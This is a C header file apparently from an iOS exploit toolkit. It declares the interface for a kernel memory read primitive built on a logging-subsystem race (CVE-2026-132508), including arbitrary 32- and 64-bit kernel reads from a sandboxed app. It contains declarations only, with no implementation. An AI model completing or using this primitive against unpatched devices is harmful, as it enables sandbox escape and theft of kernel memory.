// lograce_kread.h — CVE-2026-132508: Logging subsystem race → kernel memory disclosure
// By Stefan Esser — race condition in the unified logging subsystem
// that allows reading kernel memory from a sandboxed app.
// Fixed in iOS 27.2, live on beta 3.

#ifndef LOGRACE_KREAD_H
#define LOGRACE_KREAD_H

#include <stdint.h>
#include <stdbool.h>

typedef struct {
    bool log_reachable;      // logging subsystem race path is accessible
    bool race_won;           // race condition was triggered
    bool kread_ready;        // kernel read primitive is ready
    uint32_t leaked_bytes;   // bytes of kernel memory leaked
    char detail[256];
} lograce_kread_result_t;

/// Probe logging subsystem race accessibility.
lograce_kread_result_t lograce_kread_probe(void);

/// Setup the kread primitive via logging race.
lograce_kread_result_t lograce_kread_setup(void);

/// Read 4 bytes from kernel address.
uint32_t lograce_kread32(uint64_t addr);

/// Read 8 bytes from kernel address.
uint64_t lograce_kread64(uint64_t addr);

/// Get raw leaked data buffer.
const uint8_t *lograce_kread_get_leak(size_t *out_len);

/// Check if kread is ready.
bool lograce_kread_is_ready(void);

/// Teardown.
void lograce_kread_teardown(void);

/// Last detail string from setup.
const char *lograce_kread_last_detail(void);

#endif
